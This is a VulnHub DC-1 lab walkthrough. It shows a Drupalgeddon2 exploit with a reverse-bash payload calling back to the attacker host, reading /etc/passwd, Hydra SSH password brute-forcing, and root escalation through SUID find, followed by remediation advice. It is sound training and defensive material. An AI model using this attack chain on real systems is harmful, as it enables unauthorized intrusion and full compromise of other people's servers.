# DC-1 — VulnHub Boot2Root

A beginner-friendly boot2root lab covering network reconnaissance, Drupal enumeration, exploitation of **Drupalgeddon2 (CVE-2018-7600)**, SSH access, and Linux privilege escalation through a SUID-enabled `find` binary.

> **Lab safety:** This walkthrough documents an intentionally vulnerable VulnHub virtual machine in an isolated lab network. Only use these techniques on systems you own or are explicitly authorized to test.

## Lab details

| Item | Details |
|---|---|
| Platform | VulnHub — DC-1 |
| Target | DC-1 virtual machine |
| Target IP during this reproduction | `172.16.0.47` |
| Attacker IP during this reproduction | `172.16.0.2` |
| Attacker OS | Parrot OS |
| Main services | SSH (22), HTTP (80), RPCbind (111) |
| Web application | Drupal 7 |
| Main vulnerability | Drupalgeddon2 — CVE-2018-7600 |
| Privilege escalation | SUID `/usr/bin/find` |

**Network note:** My original notes used `192.168.1.46` as the target and `192.168.1.40` as the attacker. I reproduced the lab later on a different isolated subnet; the screenshots in this folder use `172.16.0.47` and `172.16.0.2`.

## Attack path

1. Discover the DC-1 host on the lab network.
2. Scan ports and identify SSH, HTTP, and RPCbind.
3. Identify the Drupal 7 web application.
4. Exploit Drupalgeddon2 to obtain an initial shell as the web-server user.
5. Enumerate local accounts and identify `flag4`.
6. Use Hydra to recover the `flag4` SSH password, then connect over SSH.
7. Enumerate SUID binaries and identify root-owned `/usr/bin/find`.
8. Use the SUID binary to obtain a root shell and read the final flag.

---

## 1. Reconnaissance

### Host discovery

Discover live hosts on the lab subnet:

```bash
sudo nmap -sn -T4 172.16.0.0/24
```

The sweep identified the DC-1 machine at `172.16.0.47`.

### Port and service enumeration

Scan the relevant ports and identify their services:

```bash
nmap -A -T4 -n -Pn -p 22,80,111 172.16.0.47
```

The scan identified:

| Port | Service | Finding |
|---|---|---|
| 22/tcp | SSH | OpenSSH 6.0p1 Debian |
| 80/tcp | HTTP | Apache httpd 2.2.22 |
| 111/tcp | RPCbind | RPCbind 2–4 |

Nmap's HTTP scripts also identified **Drupal 7**.

![Network discovery](Screenshots/01-network-discovery.png)

![Port and service enumeration](Screenshots/02-port-enumeration.png)

### Confirming the web application

I checked the HTTP response headers:

```bash
curl -I http://172.16.0.47/
```

The response identified Apache and included the header:

```text
X-Generator: Drupal 7
```

I also inspected the site's `robots.txt` file:

```bash
curl http://172.16.0.47/robots.txt
```

This exposed standard Drupal paths, providing further information about the web application.

## 2. Initial access — Drupalgeddon2

### Vulnerability

The target was running Drupal 7. Drupalgeddon2, tracked as **CVE-2018-7600**, is an unauthenticated remote code execution vulnerability affecting vulnerable Drupal installations. It is related to insufficient sanitization of renderable arrays in Drupal's Form API.

### Exploitation with Metasploit

I used the Metasploit module:

```text
exploit/unix/webapp/drupal_drupalgeddon2
```

The settings documented in this walkthrough are:

```text
RHOSTS   172.16.0.47
LHOST    172.16.0.2
LPORT    8888
PAYLOAD  cmd/unix/reverse_bash
TARGET   2
```

I then launched the exploit:

```text
exploit
```

The exploit returned a shell running as the web-server account, `www-data`. This provided the initial foothold on the machine.

![Drupal enumeration](Screenshots/03-drupal-enumeration.png)

![Drupalgeddon2 initial access](Screenshots/04-initial-access.png)

## 3. Local enumeration

From the initial shell, I inspected the web directory and local account database:

```bash
cat /var/www/flag1.txt
cat /etc/passwd
```

The account database contained the `flag4` user:

```text
flag4:x:1001:1001:Flag4,,,:/home/flag4:/bin/bash
```

This revealed the account's UID, home directory, and login shell. The account could then be targeted for SSH authentication.

![Local user enumeration](Screenshots/07-user-enumeration.png)

**Flag status:** I obtained Flag 1 during the lab. Flags 2 and 3 were not captured during this run, so I have not marked them as completed.

## 4. SSH access — flag4

SSH was exposed on port 22. After identifying the `flag4` account, I used Hydra with the RockYou wordlist to test SSH credentials:

```bash
hydra -vV -l flag4 -P /usr/share/wordlists/rockyou.txt ssh://172.16.0.47
```

If the RockYou wordlist is compressed, it must first be decompressed. Hydra identified a valid password for the lab account. I then connected:

```bash
ssh flag4@172.16.0.47
```

I continued the enumeration from the authenticated SSH session as `flag4`.

![SSH access as flag4](Screenshots/05-ssh-access.png.png)

> **Credential hygiene:** Do not publish the recovered password in screenshots, terminal recordings, or this repository. Redact it anywhere it appears.

## 5. Privilege escalation — SUID find

### Enumerating SUID binaries

I searched the filesystem for regular files with the SUID permission bit:

```bash
find / -perm -u=s -type f 2>/dev/null
```

The search identified `/usr/bin/find` as a root-owned SUID binary.

The SUID bit allows an executable to run with the effective user ID of its owner. Since this copy of `find` was owned by root, executing it through the SUID permission gave the process an effective UID of 0, even though the shell user was `flag4`.

![SUID enumeration](Screenshots/06-Suid-enumeration.png)

### Obtaining a root shell

The documented privilege-escalation command is:

```bash
find . -exec /bin/sh -p \; -quit
```

During my later reproduction, `/bin/sh` rejected the `-p` option (`Illegal option -p`). I therefore used Bash, which supports privileged mode, to complete the escalation:

```bash
find . -exec /bin/bash -p \; -quit
```

The report preserves the original documented command; this note records the shell-specific adjustment needed during reproduction.

- `find .` starts searching from the current directory.
- `-exec` runs the specified command for a match.
- `/bin/bash -p` starts Bash in privileged mode, preserving the elevated effective UID.
- `\;` marks the end of the command passed to `-exec`.
- `-quit` stops the search after the first match.

I verified the result with:

```bash
id
whoami
```

The identity output confirmed root access:

```text
uid=0(root) gid=0(root) groups=0(root)
```

## 6. Final flag

With root access, I read the final flag:

```bash
cat /root/thefinalflag.txt
```

![Final flag](Screenshots/08-root-and-final-flag.png)

---

## Findings and remediation

| Finding | Security impact | Defensive measure |
|---|---|---|
| Vulnerable Drupal 7 installation | Unauthenticated remote code execution | Patch Drupal to a secure supported release; Drupal 7 versions before 7.58 were affected by CVE-2018-7600. |
| Weak SSH password | A local account could be accessed through password guessing | Prefer SSH keys, disable password authentication where practical, enforce strong unique passwords, and apply rate limiting. |
| Root-owned SUID `find` binary | A low-privileged user could execute commands with root effective privileges | Remove unnecessary SUID permissions and regularly audit SUID-enabled files. |
| Sensitive configuration exposure risk | Application secrets may be exposed if configuration files are improperly protected | Restrict access to configuration files and keep secrets out of publicly accessible paths. |

A basic SUID audit can be performed with:

```bash
find / -perm -4000 -type f 2>/dev/null
```

## What I learned

- How to discover hosts and enumerate exposed services with Nmap.
- How service and HTTP response information can help identify a web application.
- How a vulnerable CMS can provide an initial foothold on a server.
- How to enumerate Linux users and move from a web-server account to an SSH user.
- How SUID affects a process's effective UID, and why a privileged shell option matters.
- Why the exact shell implementation matters: `/bin/sh` and Bash do not necessarily support the same options.

## Completion notes

I completed the DC-1 reproduction independently. I used Google/AI assistance to identify the final privilege-escalation command during the original exercise, then reproduced the process and investigated the shell-option issue during this run.

This writeup follows the documented walkthrough, with the target and attacker IP addresses updated for the reproduction network. Flags 2 and 3 remain unverified and are intentionally not claimed as captured.
